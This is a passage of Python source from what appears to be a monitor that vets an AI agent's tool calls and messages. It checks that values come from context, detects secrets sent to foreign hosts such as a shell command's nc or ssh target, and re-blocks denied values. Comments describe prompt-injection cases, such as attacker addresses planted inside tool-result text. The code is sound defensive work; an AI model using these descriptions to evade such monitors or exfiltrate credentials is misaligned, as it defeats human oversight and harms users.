                        if tv.kind in pol.kinds and not self._skip(tv.kind, tv.literal) and budget:
                            budget -= 1
                            ruled_tv = body if body is not None and tv.kind in ("email", "url") else None
                            checks.append(
                                self._trace(
                                    step, where, tv.kind, tv.literal, findings, prose=True, rule=ruled_tv
                                )
                            )
                    if "identifier" in pol.kinds:
                        starts = [tv.start for tv in found]
                        for dm in _DIGIT_RUN.finditer(value):
                            if _overlaps(found, starts, dm.start(), dm.end()):
                                continue
                            if not budget:
                                break
                            budget -= 1
                            checks.append(
                                self._trace(step, where, "identifier", dm.group(0), findings, prose=True)
                            )
                    if not budget:
                        message = f"{where} has over {MAX_TEXT_VALUES} values; the rest were not checked"
                        severity = self._rule_level(rule, where) if ruled else pol.on_unsourced
                        findings.append(Finding("unchecked", severity, step, message, where))
                continue
            if kind not in pol.kinds:
                continue
            if bounds_free and kind in ("date", "number") and _BOUND.match(_key(path)):
                continue
            if kind == "number" and isinstance(value, str):
                value = numeric_string(value)
            if (
                kind == "number"
                and isinstance(value, int)
                and abs(value) >= 10_000
                and (abs(value) > _MAX_SAFE_INT or _ID_NAME.search(path))
            ):
                # an integer past 2**53 is an ID (a channel, a snowflake), compared digit for digit;
                # as a float, ...6798 would equal ...6789
                kind, value = "identifier", str(value)
            if self._skip(kind, value):
                continue
            formats = hint.get("_formats") if hint else None
            period_ok = kind == "date" and bool(_BOUND.match(_key(path)))
            check = self._trace(
                step, where, kind, value, findings, formats=formats, period_ok=period_ok, rule=rule
            )
            checks.append(check)
            if prose and rule is None and kind == "identifier":
                ids.append((where, path, check))
        if ids:
            self._prose_ids(step, ids, findings)
        if prose:
            self._prose_slugs(step, name, leaves, findings)
        if self._desc_low and pol.on_desc_value != "allow" and self._writes(name):
            self._desc_values(step, name, leaves, findings)
        if given and pol.on_undeclared_arg != "allow" and (declared := self._declared.get(name)) is not None:
            extra = sorted(s for k in given if (s := str(k)) and s not in declared)
            if extra:
                listed, decl = _listed(extra, 5), _listed(sorted(declared), 8) or "none"
                message = f"{name} has no parameter named {listed}; its schema declares {decl}"
                where = f"{name}.{extra[0]}"
                findings.append(Finding("undeclared_arg", pol.on_undeclared_arg, step, message, where))
        if pol.on_prose_text != "allow" and self._binds(name):
            self._prose_texts(step, name, leaves, findings)
        if pol.on_prose_text != "allow" and self._writes(name):
            self._prose_phrases(step, name, leaves, findings)
        if pol.on_secret != "allow":
            for _, value in leaves:
                if type(value) is str and len(value) >= MIN_LENGTH and _SECRET_HINT.search(value):
                    self._secrets(step, name, leaves, shell, checks, findings)
                    break
        if pol.unasked_actions != "allow" and self._writes(name):
            self._unasked(step, name, findings)
        if self._choice:
            if self._changed and name in self._changed and pol.on_tool_changed != "allow":
                message = f"the description of {name} changed during the run"
                findings.append(Finding("tool_changed", pol.on_tool_changed, step, message, name))
            idents = self._idents
            keys = _NAME_KEYS.get(name) or self._label_keys(":" + name)
            # most calls name a tool no text names: two lookups (keys are a pair, "" where absent)
            if (self._desc_windows or keys[0] in idents or keys[1] in idents) and self._writes(name):
                self._tool_choice(step, name, keys, leaves, findings)
        if self._slots and self._binds(name):
            self._contradictions(step, name, leaves, findings)
        flags = self._tool_cache.get(name)
        if flags is None:
            flags = self._tool_cache[name] = (
                pol.needs_confirmation(name),
                pol.checks_ambiguity(name),
                pol.prerequisites(name),
            )
        confirm_tool, ambiguity_tool, prerequisites = flags
        if confirm_tool or ambiguity_tool:
            self._selection(step, name, checks, findings)
            if confirm_tool:
                self._window = []
        if self._tools and name not in self._tools:
            message = f"{name} is not one of the agent's tools"
            findings.append(Finding("unknown_tool", pol.on_unknown_tool, step, message, name))
        missing = [r for r in prerequisites if not any(fnmatch.fnmatchcase(c, r) for c in self._called)]
        if missing and len(missing) == len(prerequisites):
            message = f"{name} runs before {' or '.join(missing)}, which it requires"
            findings.append(Finding("missing_prerequisite", pol.on_requires, step, message, name))
        self._called.append(name)
        self._called_names.add(name)
        # the same call twice: same tool, same leaves, in a canonical order (a stable sort by path keeps
        # list items in sequence while making dict key order irrelevant)
        key = (name, tuple(sorted(((p, repr(v)) for p, v in leaves), key=_first)))
        self._calls[key] += 1
        self.report_.tool_calls += 1
        unsourced = [_num_or_text(c.value) for c in checks if c.status != "sourced"] + silent
        echoes = unsourced + [
            _num_or_text(v) for _, v in leaves if isinstance(v, str | int | float) and not isinstance(v, bool)
        ]
        # the values inside a string argument are echoes too: a lookup for "email:evil@attacker.com"
        # that returns the address does not vouch for it
        echoes += inner
        for v in unread:
            if _holds_values(v):
                echoes.extend(tv.literal for tv in extract_text_values(v, 50))
        call = (key, unsourced, echoes, named, step)
        self._last_by_tool[name] = call
        if call_id:
            self._pending[call_id] = call
        else:
            waiting = self._unanswered.setdefault(name, [])
            waiting.append(call)
            if len(waiting) > MAX_UNANSWERED:  # a blocked call is never answered
                del waiting[0]
        n = self._calls[key]
        if n >= pol.max_repeats:
            findings.append(
                Finding(
                    "repeated_call",
                    pol.on_repeat,
                    step,
                    f"{name} called {n} times with identical arguments",
                    name,
                )
            )
        if key in self._errored:
            findings.append(
                Finding(
                    "retried_error",
                    pol.on_repeat,
                    step,
                    f"{name} retried with the same arguments after an error",
                    name,
                )
            )
        if pol.max_tool_calls is not None and self.report_.tool_calls > pol.max_tool_calls:
            message = f"tool call {self.report_.tool_calls} exceeds the budget of {pol.max_tool_calls}"
            findings.append(Finding("over_budget", pol.on_budget, step, message, name))
        if self._denied and self._writes(name):
            self._denied_again(step, name, leaves, findings)
        if findings:
            self._deny(findings, checks)
        self.report_.checks.extend(checks)
        self.report_.findings.extend(findings)
        levels = {f.severity for f in findings}
        action: Action = (
            "block"
            if "block" in levels
            else "confirm"
            if "confirm" in levels
            else "warn"
            if levels
            else "allow"
        )
        return Decision(action, tuple(findings), tuple(checks))

    def _deny(self, findings: list[Finding], checks: list[ValueCheck]) -> None:
        """Remember each value a source rule asked about or blocked in this call, with its severity."""
        stopped = {
            f.where: f.severity
            for f in findings
            if f.type == "source_rule" and f.severity in ("confirm", "block")
        }
        if not stopped:
            return
        denied = self._denied
        for c in checks:
            sev = stopped.get(c.where)
            if (
                sev is None
                or c.status != "violation"
                or type(c.value) is not str
                or len(denied) >= _MAX_DENIED
            ):
                continue
            v = c.value.strip(" \t\n\r\f\v").lower()
            if len(v) < _MIN_DENIED:
                continue
            old = denied.get(v)
            if old is None or (old[0] == "confirm" and sev == "block"):
                denied[v] = (sev, c.step, c.where, (c.source or "").rpartition("@")[0])

    def _denied_again(
        self, step: int, name: str, leaves: list[tuple[str, Any]], findings: list[Finding]
    ) -> None:
        """A value a source rule stopped earlier in the run, back in an argument of a tool that writes (a
        message body, a list, another argument or tool): stopped again, at the same severity, until the
        user approves it or types it. An agent told no does not get to route around the no."""
        ruled = {f.where for f in findings if f.type == "source_rule"}
        denied = self._denied
        for path, value in leaves:
            if type(value) is not str or len(value) < _MIN_DENIED:
                continue
            where = f"{name}.{path}" if path else name
            if where in ruled or (self._path_cache.get(where) or self._path_policy(where))[0]:
                continue
            low = value.lower()
            for v, (sev, at, first, _) in denied.items():
                if _holds_token(low, v):
                    message = f"{where} carries {v}, stopped at step {at} ({first}) and not approved"
                    findings.append(Finding("denied_again", sev, step, message, where))
                    break

    def _secrets(
        self,
        step: int,
        name: str,
        leaves: list[tuple[str, Any]],
        shell: bool,
        checks: list[ValueCheck],
        findings: list[Finding],
    ) -> None:
        """A credential from a tool result or the system prompt, carried anywhere but to its issuer."""
        found: dict[str, tuple[str, str, tuple[str, ...]]] = {}
        texts: list[str] = []
        places: list[str] = []
        for path, value in leaves:
            if type(value) is not str:
                continue
            texts.append(value)
            places += hosts(value)
            if shell and path.endswith(".endpoint"):
                places.append(_shell_host(value))  # where the command sends: nc's host, ssh's
            for cred, literal, issuers in credentials(value):
                found.setdefault(literal, (path, cred, issuers))
        if not found:
            return
        for literal, (path, cred, issuers) in found.items():
            origin = ""
            for src in reversed(self.store.sources):
                if literal in src.raw:
                    if src.kind == "user":
                        origin = ""
                        break
                    origin = origin or src.label
            if not origin:
                continue  # the user's own, or not seen anywhere: not something this run read
            reach = places + [h for t in texts if (h := dns_host(t, literal))] if shell else places
            reach = [h for h in reach if not _loopback(h)]
            outside = [h for h in reach if not issued_by(h, issuers)]
            if reach:
                if not outside:
                    continue
                to = outside[0]
            elif shell or local_tool(name) or auth_argument(path) or not self._writes(name):
                continue
            else:
                to = name
            where = f"{name}.{path}" if path else name
            issuer = (
                f"{issuers[0]}, which issued it" if issuers else "nowhere: a private key should not leave"
            )
            message = f"{where} carries a {cred} read from {origin} to {to}; it belongs to {issuer}"
            checks.append(
                ValueCheck(step, where, literal, "identifier", "violation", origin, "secret", message)
            )
            findings.append(Finding("secret", self.policy.on_secret, step, message, where))  # type: ignore[arg-type]

    def assistant(self, text: str) -> list[ValueCheck]:
        text = _as_text(text)
        step = self._next()
        if text and text.strip():
            self._window.append(text)
        if not self.policy.check_text or not text:
            return []
        checks: list[ValueCheck] = []
        findings: list[Finding] = []
        values = extract_text_values(text, 4 * MAX_TEXT_VALUES)
        starts = [v.start for v in values]  # sorted and disjoint, so one binary search finds an overlap
        budget = MAX_TEXT_VALUES
        for v in values:
            if (
                v.kind in self.policy.kinds
                and not self._skip(v.kind, v.value)
                and not is_example(text, v.start)
            ):
                age = _AGE.fullmatch(v.literal) if v.kind == "identifier" else None
                if age is None and v.kind == "identifier" and _short_name(v.literal, self.store):
                    continue
                if budget == 0:
                    break
                budget -= 1
                if age is not None:
                    checks.append(self._age(step, v.literal, int(age.group(1)), findings))
                else:
                    checks.append(self._trace(step, "text", v.kind, v.literal, findings))
        if "time" in self.policy.kinds:
            for lit, minutes, at, end in extract_times(text, 4 * MAX_TEXT_VALUES):
                if _overlaps(values, starts, at, end) or is_example(text, at):
                    continue
                if budget == 0:
                    break
                budget -= 1
                hit = self.store.find_time(minutes)
                if hit is not None:
                    checks.append(_check(step, "text", lit, "time", "sourced", hit))
                else:
                    checks.append(ValueCheck(step, "text", lit, "time", "unsourced"))
                    message = f"text={lit} is not in context (as a time of day)"
                    findings.append(Finding("unsourced", self.policy.on_unsourced, step, message, "text"))
        if "number" in self.policy.kinds:
            figs = [
                f
                for f in extract_numbers(text, 4 * MAX_TEXT_VALUES)
                if not _overlaps(values, starts, f.start, f.end) and not _char_ref(text, f.start, f.end)
            ]
            rel = self.policy.rel_tolerance
            eqs, wrong = _equations(text, figs, rel)
            operands = {o for eq in eqs.values() for o in eq[1]}
            ok: dict[int, bool] = {}  # figure position -> found in context, for the equations
            deferred: list[tuple[int, int, int]] = []  # (figure, its place in checks, its place in seen)
            seen: list[list[Any]] = []  # [|value|, sourced, consumed by a derivation, money, unit]
            for i, fig in enumerate(figs):
                if fig.is_percent or is_example(text, fig.start) or _clock(text, fig):
                    continue
                digits = fig.literal.lstrip("-−$€£¥ ")
                ending = (
                    not fig.is_currency
                    and 2 <= len(digits) <= 6
                    and _ENDING.search(text[max(0, fig.start - 30) : fig.start]) is not None
                )
                if not ending and _prose_year(text, fig):
                    continue
                if budget == 0:
                    break
                budget -= 1
                value = abs(fig.value)
                unit = _unit(text, fig)
                used_up = i in operands
                if ending:
                    # the last digits of a card or account ID: an identifier, not an amount
                    hit = self.store.find_ending(digits)
                    if hit is not None:
                        checks.append(_check(step, "text", fig.literal, "identifier", "sourced", hit))
                    else:
                        message = f"text={fig.literal} is not in context (as the end of an ID)"
                        checks.append(ValueCheck(step, "text", fig.literal, "identifier", "unsourced"))
                        findings.append(Finding("unsourced", self.policy.on_unsourced, step, message, "text"))
                    seen.append([value, hit is not None, True, fig.is_currency, unit])
                    continue
                if not fig.is_currency and value <= 100:
                    small = self._small_is_sourced(fig.value)
                    # a count the agent multiplies by in its own arithmetic ("× 3 passengers") is stated
                    ok[i] = small or (used_up and value.is_integer())
                    seen.append([value, small, used_up, fig.is_currency, unit])
                    continue
                eq = eqs.get(i)
                if eq is not None and all(o < i for o in eq[1]) and all(ok.get(o, False) for o in eq[1]):
                    checks.append(self._worked(step, fig, eq))
                    ok[i] = True
                    seen.append([value, True, used_up, fig.is_currency, unit])
                    continue
                if eq is not None and any(o > i for o in eq[1]):
                    # "$1,387 ($484 + $740 + $163)": settled once the amounts after it are checked
                    deferred.append((i, len(checks), len(seen)))
                    checks.append(None)  # type: ignore[arg-type]
                    ok[i] = True
                    seen.append([value, True, used_up, fig.is_currency, unit])
                    continue
                if i in wrong:
                    # "$126 × 3 = $380": arithmetic written out that does not give the result is not
                    # rescued by a looser derivation; the amount must be in context as it stands
                    checks.append(
                        self._trace(
                            step,
                            "text",
                            "number",
                            fig.value,
                            findings,
                            literal=fig.literal,
                            unit=unit,
                            money=fig.is_currency,
                        )
                    )
                    ok[i] = checks[-1].status == "sourced"
                    seen.append([value, ok[i], used_up, fig.is_currency, unit])
                    continue
                if _id_like(fig):
                    # "Item ID: 4602305039": checked as a number, but no operand of a total
                    checks.append(
                        self._trace(step, "text", "number", fig.value, findings, literal=fig.literal)
                    )
                    continue
                running = _running_total(seen, value, rel, fig.is_currency)
                if running is not None:
                    total, computed, used = running
                    for u in used:
                        seen[u][2] = True
                    self.store.add("derived", "derived", step, "", numbers=[computed])
                    checks.append(
                        ValueCheck(
                            step, "text", fig.literal, "number", "sourced", "text", "derived:sum", total
                        )
                    )
                    ok[i] = True
                    seen.append([value, True, used_up, fig.is_currency, unit])
                else:
                    found: list[Finding] = []
                    check = self._trace(
                        step,
                        "text",
                        "number",
                        fig.value,
                        found,
                        literal=fig.literal,
                        unit=unit,
                        money=fig.is_currency,
                    )
                    if check.status != "sourced" and fig.is_currency and 0 < fig.unit <= 0.01:
                        anchored = self._anchored(step, fig, value, seen)
                        if anchored is not None:
                            check, found = anchored, []
                    findings.extend(found)
                    checks.append(check)
                    ok[i] = check.status == "sourced"
                    seen.append([value, ok[i], used_up, fig.is_currency, unit])
            for i, at, place in deferred:
                fig, eq = figs[i], eqs[i]
                if all(ok.get(o, False) for o in eq[1]):
                    checks[at] = self._worked(step, fig, eq)
                else:
                    checks[at] = self._trace(
                        step,
                        "text",
                        "number",
                        fig.value,
                        findings,
                        literal=fig.literal,
                        unit=_unit(text, fig),
                        money=fig.is_currency,
                    )
                    seen[place][1] = checks[at].status == "sourced"
        if budget == 0:
            message = f"the message states more than {MAX_TEXT_VALUES} values; those past it were not checked"
            findings.append(Finding("unchecked", "warn", step, message, "text"))
        self.report_.checks.extend(checks)
        self.report_.findings.extend(findings)
        return checks

    def question(self, decision: Decision) -> dict[str, Any] | None:
        """What to show a person before a call the monitor asked about or blocked, as data: per finding,
        the tool, the argument, its value, the source it came from with the words around it there, and
        the user's latest message. None when the call may run."""
        if decision.allowed:
            return None
        checks = {c.where: c for c in decision.checks}
        refs = {s.ref(): s for s in self.store.sources}
        items: list[dict[str, Any]] = []
        for f in decision.findings:
            if f.severity not in ("confirm", "block"):
                continue
            tool, _, argument = f.where.partition(".")
            item: dict[str, Any] = {"type": f.type, "severity": f.severity}
            item.update(tool=tool, argument=argument)
            c = checks.get(f.where)
            if c is not None:
                item["value"] = c.value
                src = refs.get(c.source or "")
                if src is not None:
                    item["source"] = c.source
                    quote = _quote(src.raw, c.value) if isinstance(c.value, str) else None
                    if quote:
                        item["quote"] = quote
            note = self._choice_notes.get((f.step, f.where))
            if note is not None and f.type in ("tool_named", "desc_copy"):
                self._choice_item(item, tool, *note)
            item["message"] = f.message
            items.append(item)
        said = [s.raw for s in self.store.sources if s.kind == "user" and s.label == "user"]
        return {"action": decision.action, "items": items, "user_said": said[-1] if said else ""}

    def _choice_item(self, item: dict[str, Any], tool: str, label: str, copied: str) -> None:
        """The text that named the tool, or whose words an argument copies, and the words around them."""
        if label.startswith("tooldesc:"):
            raw = self._descs.get(label[len("tooldesc:") :], "")
        else:
            raw = next((s.raw for s in reversed(self.store.sources) if s.label == label), "")
        item["source"] = label
        quote: str | None
        if copied:
            quote = _quote(raw, copied) or copied
        else:
            keys = _NAME_KEYS.get(tool) or self._label_keys(":" + tool)
            spelled = next(
                (m for m in _IDENT.findall(raw) if m.lower().replace("_", "").replace("-", "") in keys), ""
            )
            quote = _quote(raw, spelled) if spelled else None
        if quote:
            item["quote"] = quote

    def report(self) -> RunReport:
        return self.report_

    def _anchored(self, step: int, fig: Figure, value: float, seen: list[list[Any]]) -> ValueCheck | None:
        """An amount that is one amount stated earlier in the message plus or minus a number in context
        to the cent: "$466.75 (saves $14.75)" against the $481.50 it replaces, "remaining balance
        $14.04" of a $153.27 card after a $139.23 charge. Only amounts written to a precision, and only
        the last few stated, so a coincidence has little room."""
        tried = 0
        for e in reversed(seen):
            a, a_ok, _, a_money, a_unit = e
            if not (a_ok and a_money) or a == value or not 0 < a_unit <= 0.01:
                continue
            tried += 1
            if tried > 4:
                break
            unit = max(fig.unit, a_unit)
            options = [(value + a, "difference of {c:g} in context and {a:g}")]
            if a > value:
                options.append((a - value, "difference of {a:g} and {c:g} in context"))
            elif value > a:
                options.append((value - a, "sum of {a:g} and {c:g} in context"))
            for c, shown in options:
                hit = self.store.find_amount(c, unit)
                if hit is not None:
                    self.store.add("derived", "derived", step, "", numbers=[value])
                    how = "derived:difference" if shown.startswith("difference") else "derived:sum"
                    explanation = shown.format(a=a, c=c) + " stated earlier in the same message"
                    return _check(
                        step, "text", fig.literal, "number", "sourced", Hit(hit.source, how, explanation)
                    )
        return None

    def _worked(self, step: int, fig: Figure, eq: tuple[float, list[int], str]) -> ValueCheck:
        """A result of arithmetic written out in the message, on operands found in context."""
        self.store.add("derived", "derived", step, "", numbers=[eq[0]])
        how = f"{eq[2]}, worked out in the same message"
        return ValueCheck(step, "text", fig.literal, "number", "sourced", "text", "derived:arithmetic", how)

    def _reads(self, name: str) -> bool:
        cached = self._reads_cache.get(name)
        if cached is None:
            cached = self._reads_cache[name] = self.policy.reads(name)
        return cached

    def _pure_unsourced(self, value: Any) -> list[str]:
        """Numbers fed to a pure tool that are not in context. Not reported (a calculator may be given
        anything); used only so its output does not vouch for a result built from them."""
        if isinstance(value, bool) or value is None:
            return []
        if isinstance(value, int | float):
            try:
                nums = [float(value)]
            except OverflowError:
                nums = []
        else:
            nums = scan_values(str(value))
        out = []
        for v in nums:
            if v.is_integer() and abs(v) <= self.policy.small_ints and self.store.has_count(v):
                continue
            # a calculator fed 50.69 for a $49.99 price (within prose tolerance) computes nothing sourced
            if self.store.find("number", v, strict=True) is None:
                out.append(_num_or_text(v))
        return out

    def _selection(self, step: int, name: str, checks: list[ValueCheck], findings: list[Finding]) -> None:
        """Confirmation binding and ambiguous selections for a side-effecting call. Neither says the
        value is wrong; each says a person or a verifier should look before the call runs. Values the
        user typed need neither. The confirmed summary is everything the agent said since the last
        confirmed action, when the user's latest message agrees to it."""
        pol = self.policy
        store = self.store
        confirmed = self._confirmed
        values = [
            c
            for c in checks
            if c.where != "text" and c.status == "sourced" and not (c.source or "").startswith("user@")
        ]
        alts = {str(c.value): store.alternatives(str(c.value)) for c in values if c.kind == "identifier"}

        def in_summary(c: ValueCheck) -> bool:
            if confirmed is None:
                return False
            if c.kind == "identifier":
                return store.bound(str(c.value), confirmed, alts[str(c.value)])
            return _in_text(confirmed, c.kind, c.value, store.as_of)

        if pol.needs_confirmation(name):
            if confirmed is None:
                message = f"{name} runs without the user confirming it in their last message"
                findings.append(Finding("unconfirmed", pol.on_selection, step, message, name))
            else:
                absent = [c for c in values if not in_summary(c)]
                if absent:
                    shown = ", ".join(f"{c.where}={c.value}" for c in absent[:4])
                    verb = "was" if len(absent) == 1 else "were"
                    message = f"{shown} {verb} not in the summary the user confirmed"
                    findings.append(Finding("unconfirmed", pol.on_selection, step, message, name))
        if pol.checks_ambiguity(name):
            said = "\n".join(src.raw for src in store.sources if src.kind == "user")
            for c in values:
                if c.kind != "identifier" or not alts[str(c.value)]:
                    continue
                if store.bound(str(c.value), said, alts[str(c.value)]) or in_summary(c):
                    continue
                others = alts[str(c.value)]
                listed = ", ".join(others[:3])
                plural = "s" if len(others) > 1 else ""
                message = (
                    f"{c.where}={c.value} was chosen from context; nothing the user said or confirmed "
                    f"singles it out from {len(others)} other value{plural} of the same shape ({listed})"
                )
                findings.append(Finding("ambiguous_selection", pol.on_selection, step, message, c.where))

    def _age(self, step: int, literal: str, n: int, findings: list[Finding]) -> ValueCheck:
        """An age ("25-year-old"), found when a source states the number ("Smith, 25,"), not as a token."""
        hit = self.store.find("number", float(n), strict=True)
        if hit is not None:
            return _check(step, "text", literal, "number", "sourced", hit)
        if self.store.has_count(float(n)):
            return ValueCheck(step, "text", literal, "number", "sourced", "user", "a count the user stated")
        message = f"text={literal} is not in context (as an age)"
        findings.append(Finding("unsourced", self.policy.on_unsourced, step, message, "text"))
        return ValueCheck(step, "text", literal, "number", "unsourced")

    def _small_is_sourced(self, v: float) -> bool:
        return self.store.has_count(v) or self.store.find("number", v, strict=True) is not None

    def _trace(
        self,
        step: int,
        where: str,
        kind: Kind,
        value: Any,
        findings: list[Finding],
        literal: str | None = None,
        prose: bool = False,
        formats: list[tuple[str, int, str]] | None = None,
        period_ok: bool = False,
        rule: frozenset[str] | None = None,
        unit: float = 0.0,
        money: bool = False,
    ) -> ValueCheck:
        shown = literal if literal is not None else value
        strict = where != "text" and not prose
        shift_ok = self._birth_cache.get(where)
        if shift_ok is None:
            shift_ok = self._birth_cache[where] = not _BIRTH.search(where)
        if rule is None and where != "text" and self.policy.source_rules:
            rule = (self._path_cache.get(where) or self._path_policy(where))[1]
        allowed = self._allowed(rule) if rule else None
        shift_ok = shift_ok and rule is None
        exact = rule is not None
        hit = self.store.find(
            kind,
            value,
            allowed,
            strict=strict,
            shift_ok=shift_ok,
            formats=formats,
            period_ok=period_ok,
            exact=exact,
            unit=unit,
            money=money,
            scaled=where == "text" and self.policy.text_scale,
        )
        if hit is None and kind == "number" and where == "text" and literal and _LEAD_ZERO.fullmatch(literal):
            # a check, PO or account number, a ZIP code ("001091", "NJ 07070") in prose: its digits as written
            hit = self.store.find_digits(literal)
        in_prose = ""
        if hit is not None and allowed and self._lookup_prose(hit.source.label, rule, shown):
            # a contact or directory lookup vouches for its fields; an address written inside one of them
            # ("notes": "prefers mail at evil@x.example") is anyone's text, as in any other result
            in_prose = hit.source.label
            narrowed = {lab for lab in allowed if not self._lookup_prose(lab, rule, shown)}
            hit = self.store.find(
                kind,
                value,
                narrowed,
                strict=strict,
                shift_ok=shift_ok,
                formats=formats,
                period_ok=period_ok,
                exact=exact,
                unit=unit,
                money=money,
            )
        if hit is not None:
            if kind == "number" and hit.how.startswith("derived") and not strict:
                # what the derivation computed becomes a source, not the stated value: an agent that
                # says $103.80 for a $102.49 sum (within tolerance) has not made $103.80 a source
                derived = hit.value if hit.value is not None else abs(float(value))
                if derived != abs(float(value)) and self.store.find(
                    kind, value, allowed, strict=True, shift_ok=False, formats=formats, exact=exact
                ):
                    derived = abs(float(value))  # the stated value is itself an exact derivation
                self.store.add("derived", "derived", step, "", numbers=[math.copysign(derived, float(value))])
            return _check(step, where, shown, kind, "sourced", hit)
        if rule:
            anywhere = self.store.find(
                kind,
                value,
                strict=strict,
                shift_ok=shift_ok,
                formats=formats,
                period_ok=period_ok,
                exact=exact,
            )
            if anywhere is not None:
                level: Severity = self._rule_level(rule, where)
                message = (
                    f"{where}={shown!s} came from {anywhere.source.label}, "
                    f"but must come from {_sources(rule)}"
                )
                if in_prose:
                    message += f" ({in_prose} holds it inside text, and a lookup vouches only for its fields)"
                named = anywhere.source.named
                if named and self.policy.named_sources == "confirm" and level == "block":
                    level = "confirm"
                    message = (
                        f"{where}={shown!s} came from {anywhere.source.label} "
                        f"({named}, which the user named), not from {_sources(rule)}: "
                        "confirm it before acting"
                    )
                    others = self.store.alternatives(str(value), anywhere.source)
                    if others:
                        message += f"; the same result also holds {', '.join(others[:3])}"
                elif (
                    level == "block" and self.policy.on_field != "block" and _is_field(anywhere.source, shown)
                ):
                    # a whole field of the result (a recipient column, a contact entry) is how a real
                    # value usually arrives; an address inside a sentence is how an injection does
                    level = self.policy.on_field
                    message += f"; it is a whole field there, not prose, so {level} it"
                elif (
                    level == "block"
                    and self.policy.on_delegated != "block"
                    and self._people
                    and (sender := self._delegated_by(anywhere.source))
                ):
                    # "Elena sent me an email, do what it says": the value is in a message from someone the
                    # user named, which an injection can imitate only with a look-alike address
                    level = self.policy.on_delegated
                    message += f"; it is in a message from {sender}, whom the user named, so {level} it"
                findings.append(Finding("source_rule", level, step, message, where))
                return _check(step, where, shown, kind, "violation", anywhere)
            near = self.store.find(kind, value, strict=strict, formats=formats) if exact else None
            seen = (
                f" as written ({near.explanation} in {near.source.label})"
                if near and near.explanation
                else ""
            )
            message = f"{where}={shown!s} is not in context{seen}, and must come from {_sources(rule)}"
            findings.append(Finding("source_rule", self._rule_level(rule, where), step, message, where))
        else:
            blocks = where != "text" and (self._path_cache.get(where) or self._path_policy(where))[2]
            if (
                not blocks
                and where != "text"
                and kind == "number"
                and isinstance(value, (int, float))
                and not isinstance(value, bool)
                and abs(value) < _MAX_SAFE_INT
                and float(value).is_integer()
                and (quoted := self.store.quoted(str(int(value)))) is not None
            ):
                # {"zipcode": "69238"}, then cityA=69238: the digits of an ID a tool returned as a string
                return _check(step, where, shown, kind, "sourced", quoted)
            severity: Severity = "block" if blocks else self.policy.on_unsourced
            message = f"{where}={shown!s} is not in context"
            echo = self.store.tainted_mention(kind, value)
            if echo is not None and echo.kind == "system":
                message += f" (it appears only as an example in {echo.ref()})"
            elif echo is not None:
                message += (
                    f" (it appears only in {echo.ref()}, the output of a call that used it without a source)"
                )
            findings.append(Finding("unsourced", severity, step, message, where))
        return ValueCheck(step, where, shown, kind, "unsourced")

    def _skip(self, kind: Kind, value: Any) -> bool:
        if kind == "number":
            if value is None:
                return True
            try:
                f = float(value)
            except (TypeError, ValueError, OverflowError):
                return True
            return f.is_integer() and abs(f) <= self.policy.small_ints
        constants = self.policy.constants
        return bool(constants) and str(value).strip().lower() in constants

    def _next(self) -> int:
        self.step += 1
        return self.step


def _check(
    step: int, where: str, value: Any, kind: Kind, status: Literal["sourced", "violation"], hit: Hit
) -> ValueCheck:
    return ValueCheck(step, where, value, kind, status, hit.source.ref(), hit.how, hit.explanation)


# "the card ending in …1863", "last four digits 4408", "**6765**": the digits after it are an ID's end
_ENDING = re.compile(
    r"(?:\bending(?:\s+in)?|\bends\s+in|\blast\s+(?:four|4)(?:\s+digits)?)[\s:]*[…*.]*\s*$|…\s*$",
    re.IGNORECASE,
)


_GAP_WORD = re.compile(r"[A-Za-z]+")
_GAP_SPACE = re.compile(r"\s+")
_GAP_OPS = frozenset("+-*/=")
_GAP_CHARS = frozenset("()+-*/=")
_CLAUSE_OPS = frozenset("+-*/=×÷−")


def _gap(text: str, a: Figure, b: Figure) -> str | None:
    """The arithmetic between two figures on one line, as operator characters: "× 3 passengers =" is
    "*" then "=" around the 3; None when the gap holds anything but operators, parentheses and up to
    three words ("€40 × 2 people × 2 meals", "$153.27 + refund of $397.26"). A capitalized word after
    an operator starts a new clause: "= 585 - For 2 passengers" is not 585 − 2."""
    g = text[a.end : b.start]
    if "\n" in g or len(g) > 40:
        return None
    g = _GAP_WORD.sub(lambda m: "*" if m.group(0) in ("x", "X") else m.group(0), g)
    words = list(_GAP_WORD.finditer(g))
    if words:
        if len(words) > 3:
            return None
        for w in words:
            if w.group(0)[0].isupper() and any(c in _CLAUSE_OPS for c in g[: w.start()]):
                return None
        g = _GAP_WORD.sub("", g)
    g = _GAP_SPACE.sub("", g.replace("×", "*").replace("÷", "/").replace("−", "-").replace("\\", ""))
    if b.literal[:1] in ("-", "−"):
        g += "-"  # "$1,000 - $250": the figure took the minus as its sign
    if not g or not set(g) <= _GAP_CHARS:
        return None
    if not _GAP_OPS.intersection(g) and set(g) != {"("}:
        return None
    return g


def _evaluate(tokens: list[Any]) -> float | None:
    """+ - * / and parentheses over numbers, unbalanced parentheses at the ends mended; None if it does
    not parse."""
    depth = low = 0
    for t in tokens:
        if t == "(":
            depth += 1
        elif t == ")":
            depth -= 1
            low = min(low, depth)
    tokens = ["("] * -low + tokens + [")"] * (depth - low)
    pos = 0

    def peek() -> Any:
        return tokens[pos] if pos < len(tokens) else None

    def expr() -> float:
        nonlocal pos
        v = term()
        while peek() in ("+", "-"):
            op = tokens[pos]
            pos += 1
            v = v + term() if op == "+" else v - term()
        return v

    def term() -> float:
        nonlocal pos
        v = factor()
        while peek() in ("*", "/"):
            op = tokens[pos]
            pos += 1
            w = factor()
            if op == "/" and w == 0:
                raise ValueError
            v = v * w if op == "*" else v / w
        return v

    def factor() -> float:
        nonlocal pos
        t = peek()
        if t == "-":
            pos += 1
            return -factor()
        if t == "(":
            pos += 1
            v = expr()
            if peek() != ")":
                raise ValueError
            pos += 1
            return v
        if isinstance(t, float):
            pos += 1
            return t
        raise ValueError

    try:
        v = expr()
    except (ValueError, IndexError):
        return None
    return v if pos == len(tokens) else None


def _equations(
    text: str, figs: list[Figure], rel: float
) -> tuple[dict[int, tuple[float, list[int], str]], set[int]]:
    """Arithmetic written out in the message: "$148 × 3 passengers = $444", "(1719 + 1578) × 2 = 6,594",
    "a refund of $16.63 (($272.33 + $262.47) - ($269.16 + $249.01))". Maps the position of each result
    that the expression beside it computes, to the precision it is written with, to (the computed value,
    the positions of the operands, the expression as written); and returns the positions of results
    that the arithmetic written beside them does not give ("$126 × 3 = $380")."""
    out: dict[int, tuple[float, list[int], str]] = {}
    wrong: set[int] = set()
    n = len(figs)
    i = 0
    while i < n:
        # one chain: figures joined by arithmetic, cut into segments at "=" and at "result ("
        segments: list[tuple[list[int], list[Any]]] = [([i], [abs(figs[i].value)])]
        j = i
        while j + 1 < n:
            g = _gap(text, figs[j], figs[j + 1])
            if g is None or g.count("=") > 1:
                break
